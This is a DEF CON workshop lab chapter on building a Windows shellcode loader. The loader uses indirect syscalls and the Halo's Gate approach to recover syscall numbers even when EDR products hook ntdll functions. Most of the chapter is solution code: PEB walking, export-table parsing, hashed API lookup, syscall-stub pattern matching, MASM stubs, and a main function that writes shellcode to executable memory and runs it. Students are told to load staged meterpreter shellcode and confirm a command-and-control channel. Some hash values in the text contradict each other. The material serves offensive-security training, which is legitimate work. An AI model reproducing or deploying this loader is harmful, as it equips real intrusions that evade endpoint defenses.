## LAB Exercise: Indirect Syscalls and Hooked SSNs

In the last bonus chapter we further developed our indirect syscall loader and saw how it is possible to get the System Service Numbers (SSNs) dynamically by a combination of walking the PEB and then parsing the functions of EAT from ntdll.dll. Compared to the indirect syscall loader which uses ``GetProcAddress`` to get the SSNs, the problem is solved when ``GetProcAddress`` is hooked by the EDR. But what if the EDR hooks one of our native functions or all the native functions we use in our indirect syscall loader POC? In this case we need to rethink our strategy. 

Remember why we use direct or indirect syscalls in the first place? Because if an EDR uses user mode hooks, we want to bypass those hooks. But if we do not hardcode the SSNs in our POC - because we usually do not know which version of Windows is running on our target - we have to retrieve the SSNs dynamically at runtime. But if the EDR hooks some or all of the native functions we use in our POC, we run into a bit of a chicken/egg problem. And why is that? Because if the EDR hooks the native function and we would try to retrieve the SSN dynamically, we would end up running into the hook and not retrieving the SSN. 

<img width="1000" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/cefdb3e9-cbdc-4e13-bc2a-3d2ebc952610">


Therefore smart people developed new techniques or POCs to solve also that problem. 
- In context of direct syscalls Halos Gate by Reenz0h from @SEKTOR7net
- In context of direct syscalls [TartarusGate](https://github.com/trickster0/TartarusGate) by trickster0
- In context of indirect syscalls [RecycledGate](https://github.com/thefLink/RecycledGate) by thefLink from @codewhitesec

In short, compared to Hell's Gate, Halo's Gate makes it possible to dynamically retrieve SSNs from native functions in ntdll.dll, even if the native functions are hooked by the EDR. Therefore, Halo's Gate first checks if a SSN is hooked or not. If the SSN is hooked, it checks if the up or down neighboring SSNs are also hooked or not. Based on this and the fact that SSNs follow a linear incrementation/decrementation, it is possible to calculate the correct SSN for the needed native function, even if the function is hooked by an EDR. In detail, the code of Halos Gate is a bit more complex. If you want to learn more about Halos Gate, you can take a look at the [short description](https://blog.sektor7.net/#!res/2021/halosgate.md) of Halo's Gate. In addition, I suggest you take a look at the [RED TEAM Operator: Windows Evasion course](https://institute.sektor7.net/rto-win-evasion) from Sector 7, where the approach to Halo's Gate is discussed in detail. 

The Halos Gate POC is currently not freely available, but there are other POCs that use the same concept to dynamically retrieve SSNs from ntdll.dll, even if the native functions are hooked to an EDR. In the context of direct syscalls we can use the **Tartarus Gate** POC by **trickster0**, which is largely the same as the Halos Gate POC, and in the context of indirect syscalls we can use the **Recyled Gate** POC by **theflink**. 

However, for this tutorial, we will create our own **indirect syscall loader** that is able to execute indirect syscalls even if the native functions are hooked. In other words, we want to improve our indirect syscall loader by **implementing the Halos Gate approach** in the context of dynamically retrieving `System Service Numbers` (SSNs).

The **code template** for this tutorial which must be completed by the student can be found **[here](https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/tree/main/06_Bonus_Chapter_3_POC/IDSC_PEB_EAT_HOOKED_SSN)**.

## Exercise Tasks: 
### Implementing the Halos Gate concept 

### Build Indirect Syscall Loader
| Task Nr.   | Task Description |
| :---:      | ---              |
| 1          | Download the indirect syscall loader poc from the code section of this chapter.                 |
| 2          | Most of the code is already implemented in the poc. However, you have to complete the indirect syscall loader by performing the following tasks: <ul><li>Create a new header file ``syscalls.h`` and use the supplied code for syscalls.h, which follows in this playbook. Also include syscalls.h in the main code as header syscalls.h.</li><li>Import the ``syscalls.asm`` file as a resource and complete the assembly code by adding the missing assembler code for the remaining three native APIs following the scheme of the already implemented code for NtAllocateVirtualMemory. </li><li>Enable Microsoft Macro Assembler (MASM) in the direct syscall poc in Visual Studio.</li><li>Use the python script hash.py in the code folder of this section and calculate the hash for `NtAllocateVirtualMemory`, `NtProtectVirtualMemory`, `NtCreateThreadEx` and `NtWaitForSingleObject`. Then add the calculated hashes on the correct places in the main function of this code</li><li>Complete the missing bytes for pattern matching in the `GetsyscallNum` and `GetsyscallInstr` function. </li><li>Fill in the correct byth length for the `UP` and `DOWN` definitions at the top of the code.</ul>                |
| 3          | Create a staged x64 meterpreter shellcode with msfvenom, copy it to the poc and compile the poc.                |
| 4          | Create and run a staged x64 meterpreter listener using msfconsole.                 |
| 5          | Run your compiled .exe and check that a stable command and control channel opens.                 |

### Analyse the Loader
| Task Nr.   | Task Description |
| :---:      | ---              |
| 6          | Use **x64dbg** to debug or analyse the loader. <ul><li>What differences can you see between this loader which uses the Halos Gate approach and the loader from Bonus chapter 2?</li></ul>                   |



## Visual Studio
To get a better understanding of the code template, let's go through it step by step. If you need to complete a section of code, it will be marked as a task.


### Header File
Again, we **no longer ask ntdll.dll** for the function definition of the native APIs we are using. Therefore, as we already know, we need to define or **directly implement** the structure for all four native functions in a header file. Again, the header file should be named **syscalls.h**. If you look at the code for `syscalls.h` from this Indirect Syscall POC and compare it with the Indirect Syscall POCs from the previous chapters, you will see that an additional structure is defined for `LDR_MODULE`, which is needed for the PEB walk.  

#### `Task`
The code for **syscalls.h** is already complete and can be found in this code section, but the **file does not currently exist** in the syscall poc folder, your **task** is to add a new header file called syscalls.h and implement the required code. The code for the syscalls.h file can be found in the code section below. You will also need to include the `syscalls.h` header file in the main code. 

<details>
<summary>Code</summary>

```C++

#ifndef _SYSCALLS_H  // If _SYSCALLS_H is not defined then define it and the contents below. This is to prevent double inclusion.
#define _SYSCALLS_H  // Define _SYSCALLS_H

#include <windows.h>  // Include the Windows API header

#ifdef __cplusplus   // If this header file is included in a C++ file, then this section will be true
extern "C" {         // This is to ensure that the names of the functions are not mangled by the C++ compiler and are in C linkage format
#endif

    EXTERN_C VOID PrepareSSN(DWORD SSN);

    EXTERN_C NTSTATUS NtAllocateVirtualMemory(
        HANDLE    ProcessHandle,
        PVOID* BaseAddress,
        ULONG_PTR ZeroBits,
        PSIZE_T   RegionSize,
        ULONG     AllocationType,
        ULONG     Protect
    );

    EXTERN_C NTSTATUS NtProtectVirtualMemory(
        IN HANDLE ProcessHandle,
        IN OUT PVOID* BaseAddress,
        IN OUT PSIZE_T RegionSize,
        IN ULONG NewProtect,
        OUT PULONG OldProtect);

    EXTERN_C NTSTATUS NtCreateThreadEx(
        OUT PHANDLE hThread,
        IN ACCESS_MASK DesiredAccess,
        IN PVOID ObjectAttributes,
        IN HANDLE ProcessHandle,
        IN PVOID lpStartAddress,
        IN PVOID lpParameter,
        IN ULONG Flags,
        IN SIZE_T StackZeroBits,
        IN SIZE_T SizeOfStackCommit,
        IN SIZE_T SizeOfStackReserve,
        OUT PVOID lpBytesBuffer
    );

    EXTERN_C NTSTATUS NtWaitForSingleObject(
        IN HANDLE         Handle,
        IN BOOLEAN        Alertable,
        IN PLARGE_INTEGER Timeout
    );


    struct LDR_MODULE {
        LIST_ENTRY e[3];
        HMODULE base;
        void* entry;
        UINT size;
        UNICODE_STRING dllPath;
        UNICODE_STRING dllname;
    };

    EXTERN_C VOID PrepareSSN(DWORD SSN);
    EXTERN_C VOID PrepareSyscallInst(INT_PTR syscallInstr);

    EXTERN_C NTSTATUS NtCreateFile(
        PHANDLE            FileHandle,
        ACCESS_MASK        DesiredAccess,
        POBJECT_ATTRIBUTES ObjectAttributes,
        PIO_STATUS_BLOCK   IoStatusBlock,
        PLARGE_INTEGER     AllocationSize,
        ULONG              FileAttributes,
        ULONG              ShareAccess,
        ULONG              CreateDisposition,
        ULONG              CreateOptions,
        PVOID              EaBuffer,
        ULONG              EaLength
    );

#ifdef __cplusplus  // End of the 'extern "C"' block if __cplusplus was defined
}
#endif

#endif // _SYSCALLS_H  // End of the _SYSCALLS_H definition
```

</details> 

<details>
<summary>Solution</summary>   
    <p align="center">
<img width="500" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/f64aaed2-aea6-4999-88ce-875520f435dc"> 
    </p>
    <p align="center">   
    <img width="800" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/b519f980-1b34-4a89-8baf-acafdd45a776">
    </p>
    <p align="center">
    <img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/6dd8919f-6594-453c-a9d0-e530df79606f">
    </p>
</details> 


### Assembly Instructions
Also in case of this indirect syscall POC, we do not want to ask ntdll.dll for the syscall stub or the content or code of the syscall stub (assembly instructions ``mov r10, rcx``, ``mov eax, SSN`` etc.) of the native functions we use, instead we have to implement the necessary assembly code in the assembly itself. Because we are creating an indirect syscall POC we also want in this case, that the syscall instruction is executed from the memory of ntdll.dll and by this ntdll.dll for this thread is put onto the top of the callstack after execution. To do this, in this case the `syscall` instruction is replaced by `jmp qword ptr syscallInstr`.

Also in this case, instead of using a tool to create the necessary assembly instructions, for the best learning experience we will **manually implement** the **assembly code** also in this indirect syscall poc. To do this, you will find a file called ``syscalls.asm`` in the indirect syscall loader poc directory, which contains some of the required assembler code. 

#### `Task` 
It is **your task** to **add** the ``syscalls.asm`` file as a resource (existing item) to the indirect syscall loader project and **complete the assembler code and C code** for the other three missing native APIs ``NtProtectVirtualMemory``, ``NtCreateThreadEx`` and ``NtWaitForSingleObject``.

If you are unable to complete the assembly code at this time, you can use the assembly code from the solution and paste it into the ``syscalls.asm`` file in the **indirect syscall loader poc**.
<details>
    <summary>Solution</summary>

```asm

.data
	SSN DWORD 000h
	syscallInstr QWORD 0h

.code

	PrepareSSN proc
					mov SSN, ecx
					ret
	PrepareSSN endp

	PrepareSyscallInst proc
			                mov syscallInstr, rcx
			                ret
	PrepareSyscallInst endp

	NtAllocateVirtualMemory proc
					mov r10, rcx
					mov eax, SSN
					jmp	qword ptr syscallInstr
					ret
	NtAllocateVirtualMemory endp

	NtProtectVirtualMemory proc
					mov r10, rcx
					mov eax, SSN
					jmp	qword ptr syscallInstr
					ret
	NtProtectVirtualMemory endp

	NtCreateThreadEx proc
					mov r10, rcx
					mov eax, SSN
					jmp	qword ptr syscallInstr
					ret
	NtCreateThreadEx endp

	NtWaitForSingleObject proc
					mov r10, rcx
					mov eax, SSN
					jmp	qword ptr syscallInstr
					ret
	NtWaitForSingleObject endp

end
```
    
</details>



### Microsoft Macro Assembler (MASM)
We have already implemented all the necessary assembler code in the syscalls.asm file. But in order for the code to be interpreted correctly within the direct syscall poc, we need to do a few things. These steps are not done in the downloadable poc and must be done manually. 

#### `Task`
First, we need to **enable support** for **Microsoft Macro Assembler (MASM)** in the Visual Studio project by enabling the option in Build Dependencies/Build Customisations.
     
<details>
<summary>Solution</summary> 
<p align="center">
<img width="1278" alt="06" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/eb83bd3a-be00-45f7-8c7b-e84870c46d1a">
<img width="590" alt="07" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/18afbe2a-543d-45f1-9cfd-0e108f8e6c94">
</p>
</details>

#### `Task`
We also need to set the **item type** of the **syscalls.asm** file to Microsoft Macro Assembler, otherwise we will get an unresolved symbol error in the context of the native APIs used in the direct syscall loader. We also set Excluded from Build to no and Content to yes. 
     
<details>
<summary>Solution</summary> 
    <p align="center">
<img width="950" alt="08" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/616cd17b-6e6b-4fcd-b82f-37aaddf8d951">
<img width="1237" alt="09" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/0fc3a48b-c973-48a8-9a48-77db12cc08cb">
<img width="778" alt="10" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/2e5e7bba-f090-4922-9b20-15e2a40dcfe2">    </p>
</details>    



### NTAPI Name to Hash
Later in the code we will see that to get the addresses of the native functions from the export directory of ntdll.dll we have to loop through the whole directory and get the names of the functions. To make this faster or more efficient, the following hash function is used in the code to convert the function names to hashes later in the `GetFunctionAddr` function.
<details>
<summary>Code</summary>
    
```C++

// Function to calculate a simple hash for a given string
DWORD calcHash(char* data) {
    DWORD hash = 0x99; // initial hash value
    for (int i = 0; i < strlen(data); i++) { // for each character in the string
        hash += data[i] + (hash << 1); // calculate hash
    }
    return hash;
}

// Function to calculate the hash of a module
static DWORD calcHashModule(LDR_MODULE* mdll) {
    char name[64]; // buffer to store the module name
    size_t i = 0;

    // copying the module name into the local buffer
    while (mdll->dllname.Buffer[i] && i < sizeof(name) - 1) {
        name[i] = (char)mdll->dllname.Buffer[i];
        i++;
    }
    name[i] = 0; // null-terminating the string
    return calcHash((char*)CharLowerA(name)); // converting the name to lower case and calculating hash
}


```
</details>


#### `Task` 
Furthermore, to be able to find the correct function name based on the hash comparison, we need to calculate the hash value for the strings or function names `NtAllocateVirtualMemory`, `NtProtectVirtualMemory`, `NtCreateThreadEx`, `NtWaitForSingleObject`. The students task is to use the following Python script and calculate the hash values for the for functions. After calculating them, note or keep all four hashes as we will need them later for the main function task.
<details>
<summary>Code</summary>
    
```Python  

import sys

# Hash function
def myHash(data):
    hash = 0x99  # initial hash value
    for i in range(0, len(data)):  # for each character in the string
        hash += ord(data[i]) + (hash << 1)  # calculate hash
    print(hash)  # print the computed hash
    return hash  # return the hash

# Main function to test the hash function
if __name__ == "__main__":
    myHash(sys.argv[1])  # compute the hash for the command-line argument


```
</details>

Based on this script, the idea is to create a file called hash.py and then calculate the hash value based on the following example.
<details>
<summary>Example</summary>
    
```Bash  
> python hash.py NtAllocateVirtualMemory

```

<p align="center">
<img width="500" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/e65c0b18-4ca7-4b8c-a477-298333a3d2c4"> 
    </p>
</details>

If it was not possible for you to complete this code section, don`t worry it will work next time and additionally you can find the calculated hashes in the following solution section.
<details>
<summary>Solution</summary>
    
```C++  

NtAllocateVirtualMemory = 18479814906352
NtProtectVirtualMemory = 6180333595348
NtCreateThreadEx = 8454456120
NtWaitForSingleObject = 2060238558140

```

<p align="center">
<img width="500" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/54d3f37a-3505-48eb-888d-2d4d54ccc2ef"> 
    </p>

</details>


### PEB Walk
The next step is to go through the `PEB` to get the base address of `ntdll.dll`. To do this we use the following code or function `GetModule`, which is already fully implemented in the code template from this chapter. If you take a closer look at this section of code, you can see that the `calcHashModule` is also used to do the hash comparison to make sure that we have the correct base address from `ntdll.dll`. 
<details>
<summary>Code</summary>
    
```C++
// Function to get the base address of a module (dll) by hash
static HMODULE GetModule(DWORD myHash) {
    HMODULE module;
    INT_PTR peb = __readgsqword(0x60); // getting a pointer to the PEB (Process Environment Block)
    auto ldr = 0x18; // offset to the PEB_LDR_DATA structure from the PEB
    auto flink = 0x10; // offset to the first entry in the InMemoryOrderModuleList linked list

    auto Mldr = *(INT_PTR*)(peb + ldr); // pointer to the PEB_LDR_DATA structure
    auto M1flink = *(INT_PTR*)(Mldr + flink); // pointer to the first LDR_MODULE structure in the list
    auto Mdl = (LDR_MODULE*)M1flink; // type casting the pointer to LDR_MODULE structure
    do {
        Mdl = (LDR_MODULE*)Mdl->e[0].Flink; // moving to the next module in the list
        if (Mdl->base != NULL) { // if the module is loaded
            if (calcHashModule(Mdl) == myHash) { // if the module's hash matches our target hash
                break;
            }
        }
    } while (M1flink != (INT_PTR)Mdl); // loop until we looped through the whole list

    module = (HMODULE)Mdl->base; // type casting the base address of the module to HMODULE
    return module;
}
```
</details>



### Export Address Table Parsing
Based on the fact that we now have the base address from `ntdll.dll` in memory, we use the following code or function called `GetFunctionAddr` which is able to access the export directory from `ntdll.dll` within the data directory within the optional header from `ntdll.dll`. By looping through the `AddressOfFunctions` in the export directory this function is able to extract the relative virtual address (`RVA`) of all native functions and by adding the base address from `ntdll.dll` we get the (absolute) address of the respective native function. Again, the `calcHashModule` is used to calculate the hashes from the exported function names and compare them with the hash values we calculated in the previous task. This code is also fully implemented in the template.
<details>
<summary>Code</summary>
    
```C++

static LPVOID GetFunctionAddr(HMODULE module, DWORD myHash) {

    PIMAGE_DOS_HEADER DOSheader = (PIMAGE_DOS_HEADER)module;
    PIMAGE_NT_HEADERS NTheader = (PIMAGE_NT_HEADERS)((LPBYTE)module + DOSheader->e_lfanew);
    PIMAGE_EXPORT_DIRECTORY EXdir = (PIMAGE_EXPORT_DIRECTORY)(
        (LPBYTE)module + NTheader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
    PDWORD fAddr = (PDWORD)((LPBYTE)module + EXdir->AddressOfFunctions);
    PDWORD fNames = (PDWORD)((LPBYTE)module + EXdir->AddressOfNames);
    PWORD  fOrdinals = (PWORD)((LPBYTE)module + EXdir->AddressOfNameOrdinals);

    for (DWORD i = 0; i < EXdir->AddressOfFunctions; i++) {
        LPSTR pFuncName = (LPSTR)((LPBYTE)module + fNames[i]);
        if (calcHash(pFuncName) == myHash) {
            return (LPVOID)((LPBYTE)module + fAddr[fOrdinals[i]]);
        }
    }
    return NULL;
}

```
     
</details>

### Main Function 
#### `Task` 
In the main function, the code is almost complete, but you need to complete or insert the hashes calculated earlier for the native function in the right place. Look at the code from the main function and check where the hash for each native function needs to be placed. This is very important for the next step or task, so that our indirect syscall loader is finally able to retrieve the correct SSN for each function.
<details>
<summary>Code</summary>
    
```C++

addr = GetFunctionAddr(ntdll, 18887768681269);

```
     
</details>


If it was not possible for you to complete this code section, don`t worry it will work next time and additionally you can find the complete code in the following solution section.
<details>
<summary>Solution</summary>
    
```C++

int main() {
    // Define shellcode to be injected.
    const char shellcode[] = "\xfc\x48\x83";


    PVOID BaseAddress = NULL; // Base address for the shellcode
    SIZE_T RegionSize = sizeof(shellcode); // Size of the shellcode region

    LPVOID addr = NULL; // Address of the function in ntdll.dll
    DWORD syscallNum = NULL; // Syscall number
    INT_PTR syscallAddr = NULL; // Address of the syscall instruction

    // Retrieve handle to ntdll.dll
    HMODULE ntdll = GetModule(4097367);

    //--------------------------------------------------------------------------------------------------------------------------------


    addr = GetFunctionAddr(ntdll, 18887768681269);     // Retrieve the address of the function within ntdll.dll that corresponds to the hash 8454456120 (NtAllocateVirtualMemory)
    syscallNum = GetsyscallNum(addr);		       // Based on the address of the function, use the GetSyscallNum function to get the S  
    syscallAddr = GetsyscallInstr(addr);	      // Now that we have the address of the function, we can find out what the address of the syscall instruction is.

    PrepareSSN(syscallNum);			// Call the external defined function PrepareSSN defined in syscalls.h to store the SSN and then pass it to the MASM code. 
    PrepareSyscallInst(syscallAddr);               // Call the external defined function PrepareSyscallInst defined in syscalls.h to store the address of the syscall instruction and then pass it to the MASM code.

    // Allocate memory for the shellcode
    NtAllocateVirtualMemory(NtCurrentProcess(), &BaseAddress, 0, &RegionSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    //--------------------------------------------------------------------------------------------------------------------------------


    // Copy the shellcode into the allocated memory region
    memcpy(BaseAddress, shellcode, sizeof(shellcode));

    //--------------------------------------------------------------------------------------------------------------------------------


    HANDLE hThread; // Handle to the newly created thread
    DWORD OldProtect = NULL; // Previous protection level of the memory region

    // Retrieve the address of NtProtectVirtualMemory in ntdll.dll
    addr = GetFunctionAddr(ntdll, 6180333595348);
    syscallNum = GetsyscallNum(addr);
    syscallAddr = GetsyscallInstr(addr);
    PrepareSSN(syscallNum);
    PrepareSyscallInst(syscallAddr);

    // Change the protection level of the memory region to PAGE_EXECUTE_READWRITE
    NtProtectVirtualMemory(NtCurrentProcess(), &BaseAddress, &RegionSize, PAGE_EXECUTE_READ, &OldProtect);


    //--------------------------------------------------------------------------------------------------------------------------------

    HANDLE hHostThread = INVALID_HANDLE_VALUE; // Handle to the host thread

    // Retrieve the address of NtCreateThreadEx in ntdll.dll
    addr = GetFunctionAddr(ntdll, 8454456120);
    syscallNum = GetsyscallNum(addr);
    syscallAddr = GetsyscallInstr(addr);
    PrepareSSN(syscallNum);
    PrepareSyscallInst(syscallAddr);
    NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, NtCurrentProcess(), (LPTHREAD_START_ROUTINE)BaseAddress, NULL, FALSE, NULL, NULL, NULL, NULL);


    //--------------------------------------------------------------------------------------------------------------------------------

    // Retrieve the address of NtWaitForSingleObject in ntdll.dll
    addr = GetFunctionAddr(ntdll, 2060238558140);
    syscallNum = GetsyscallNum(addr);
    syscallAddr = GetsyscallInstr(addr);
    PrepareSSN(syscallNum);
    PrepareSyscallInst(syscallAddr);
    NtWaitForSingleObject(hThread, FALSE, NULL);

    return 0;
}

```
     
</details>


### SSN Retrieval   
To finally retrieve the correct `SSN` for each native function from the memory of `ntdll.dll`, the calculated (absolute) memory address based on the previous steps is used to search for it in the memory of `ntdll.dll`. Then a simple pattern matching is done to check if we are reading the correct or corresponding `syscall stub` from the corresponding native function, and if so, to finally extract the `System Service Number` (SSN) and store it in the `SSN` variable. 

#### `Task`
The student's task in this code section is to use x64dbg to look at a (clean, unhooked) syscall stub from a native function, e.g. NtAllocateVirtualMemory, and identify and complete the missing bytes for the opcode comparison in the `GetsyscallNum` and `GetsyscallInstr` functions. Important note, to get the correct opcodes for comparison, you need to check the `1,2,3,6 and 7 byte` starting from `0x4c`, which is the start of each syscall stub of a native function. The `4 and 5` are not needed because these bytes represent the high and low byte for the `SSN` that should be extracted if the opcode comparisons were successful. 

**Note** that compared to the code in Bonus Chapter 2, you must also complete the byte values for the `UP` and `DOWN` neighbours.

If it was not possible for you to complete this code section, don`t worry it will work next time and additionally you can find the complete code in the following solution section.
<details>
<summary>Solution</summary>
    
```C++

// Function to retrieve syscall number given an address.
WORD GetsyscallNum(LPVOID addr) {

    WORD SSN = NULL;

    if (*((PBYTE)addr) == 0x4c
        && *((PBYTE)addr + 1) == 0x8b
        && *((PBYTE)addr + 2) == 0xd1
        && *((PBYTE)addr + 3) == 0xb8
        && *((PBYTE)addr + 6) == 0x00
        && *((PBYTE)addr + 7) == 0x00) {

        BYTE high = *((PBYTE)addr + 5);
        BYTE low = *((PBYTE)addr + 4);
        SSN = (high << 8) | low;

        return SSN;

    }

    if (*((PBYTE)addr) == 0xe9 || *((PBYTE)addr + 3) == 0xe9 || *((PBYTE)addr + 8) == 0xe9 ||
        *((PBYTE)addr + 10) == 0xe9 || *((PBYTE)addr + 12) == 0xe9) {

        for (WORD idx = 1; idx <= 500; idx++) {
            if (*((PBYTE)addr + idx * DOWN) == 0x4c
                && *((PBYTE)addr + 1 + idx * DOWN) == 0x8b
                && *((PBYTE)addr + 2 + idx * DOWN) == 0xd1
                && *((PBYTE)addr + 3 + idx * DOWN) == 0xb8
                && *((PBYTE)addr + 6 + idx * DOWN) == 0x00
                && *((PBYTE)addr + 7 + idx * DOWN) == 0x00) {
                BYTE high = *((PBYTE)addr + 5 + idx * DOWN);
                BYTE low = *((PBYTE)addr + 4 + idx * DOWN);
                SSN = (high << 8) | low - idx;

                return SSN;
            }
            if (*((PBYTE)addr + idx * UP) == 0x4c
                && *((PBYTE)addr + 1 + idx * UP) == 0x8b
                && *((PBYTE)addr + 2 + idx * UP) == 0xd1
                && *((PBYTE)addr + 3 + idx * UP) == 0xb8
                && *((PBYTE)addr + 6 + idx * UP) == 0x00
                && *((PBYTE)addr + 7 + idx * UP) == 0x00) {
                BYTE high = *((PBYTE)addr + 5 + idx * UP);
                BYTE low = *((PBYTE)addr + 4 + idx * UP);
                SSN = (high << 8) | low + idx;

                return SSN;

            }

        }

    }
}

// Function to retrieve address of syscall instruction given an address.
INT_PTR GetsyscallInstr(LPVOID addr) {
    // Check if the current bytes match the pattern from an unhooked clean syscall stub from a native function e.g. NtAllocateVirtualMemory; if so, return the syscall number.
    WORD SSN = NULL;

    if (*((PBYTE)addr) == 0x4c
        && *((PBYTE)addr + 1) == 0x8b
        && *((PBYTE)addr + 2) == 0xd1
        && *((PBYTE)addr + 3) == 0xb8
        && *((PBYTE)addr + 6) == 0x00
        && *((PBYTE)addr + 7) == 0x00) {

        return (INT_PTR)addr + 0x12;    // syscall

    }

    if (*((PBYTE)addr) == 0xe9 || *((PBYTE)addr + 3) == 0xe9 || *((PBYTE)addr + 8) == 0xe9 ||
        *((PBYTE)addr + 10) == 0xe9 || *((PBYTE)addr + 12) == 0xe9) {

        for (WORD idx = 1; idx <= 500; idx++) {
            if (*((PBYTE)addr + idx * DOWN) == 0x4c
                && *((PBYTE)addr + 1 + idx * DOWN) == 0x8b
                && *((PBYTE)addr + 2 + idx * DOWN) == 0xd1
                && *((PBYTE)addr + 3 + idx * DOWN) == 0xb8
                && *((PBYTE)addr + 6 + idx * DOWN) == 0x00
                && *((PBYTE)addr + 7 + idx * DOWN) == 0x00) {

                return (INT_PTR)addr + 0x12;
            }
            if (*((PBYTE)addr + idx * UP) == 0x4c
                && *((PBYTE)addr + 1 + idx * UP) == 0x8b
                && *((PBYTE)addr + 2 + idx * UP) == 0xd1
                && *((PBYTE)addr + 3 + idx * UP) == 0xb8
                && *((PBYTE)addr + 6 + idx * UP) == 0x00
                && *((PBYTE)addr + 7 + idx * UP) == 0x00) {

                return (INT_PTR)addr + 0x12;

            }

        }

    }

}



```

<p align="center">
<img width="900" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/1a079cc1-4d60-4cb0-9cb1-b43954562aa6"> 
</p>   
</details>

#### `Task`
You will also need to use x64dbg to find out the length of the `x64 syscall stub` from a native function, e.g. `NtProtectVirtualMemory` in `ntdll.dll`. You can use the Windows calculator in programmer mode to calculate the hex value and the corresponding decimal value. The correct decimal value must then be entered into the two definitions `UP` and `DOWN` at the top of this POC.
<details>
<summary>Solution</summary>
    
```C++

#define UP -32 
#define DOWN 32

```

<p align="center">
<img width="482" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/5a27823c-57ba-4c7e-bba3-281847e4ba1a">
</p>

<p align="center">
<img width="876" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/4843f1c3-d2e0-4be9-b40f-0fc122b003e1">
</p>

</details>



## Loader Analysis: x64dbg 
The first step is to run your direct syscall loader, check that the .exe is running and that a stable meterpreter C2 channel is open. 
Then we open x64dbg and attach to the running process, note that if you open the indirect syscall loader directly in x64dbg, you need to run the assembly first.
     
<details>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/91fdb608-8ae0-4f8a-add7-0b848f0790b2">
</p>
<p align="center">
<img width="800" alt="image" src="https://github.com/VirtualAlllocEx/DEFCON-31-Syscalls-Workshop/assets/50073731/62d42492-73ca-4124-91a1-2cc64567cce3">
</p>
</details>

#### `Task`  
Now we want to analyse the loader with x64dbg. What results do you expect?
<details>
<summary>Results</summary>




</details>



## Summary 
- Based on the Halos Gate approach, the POC dynamically retrieves SSNs from ntdll.dll as in bonus chapter 2 via walking PEB and parsing EAT. But the pattern matching section in `GetsyscallNum` `GetsyscallInstr` has been extended in a way that this POC will work even if an EDR would hook the native functions we use in this code.

## Limitations
I think Halos Gate's concept of using direct or indirect syscalls to execute shellcode is still the way to go at this point. 
Although it solves the problem in case the EDR would hook all or some of the native functions we use in our POC, using only indirect syscalls to bypass user mode hooks of EDRs could or might lead to some limitations. I use the term "might" because it depends a lot on the shellcode you use in combination with your direct or indirect syscall loader. For example, if you were using the Halos Gate technique to run brute-rate shellcode (BRc4), everything would be perfect, because the brute-rate shellcode itself also uses several evasion techniques to get around EDRs. But if you were to use an indirect syscall loader based on Halos Gate's concept (to dynamically retrieve SSNs) to run meterpreter shellcode, you will still get caught with a high probability. Why is that? Because using indirect syscalls in the loader itself has no effect on the evasion capabilities of the meterpreter shellcode. In other words, the meterpreter shellcode itself does not have evasion capabilities like direct syscalls, indirect syscalls, etc. implemented, and in this case builds the restriction. 

If you want to get rid of this problem as well, you need to implement code in your loader that is able to unhook functions that are hooked by the EDR. Compared to using direct or indirect syscalls to bypass the EDR, unhooking has a positive workaround effect on the loader and the shellcode. In other words, if you additionally unhook the hooked functions, it may be possible to use meterpreter shellcode. In detail, it is more complicated because you have to think about other defenses of EDRs like Etw, EtwTi, etc. But that is beyond the scope of this workshop.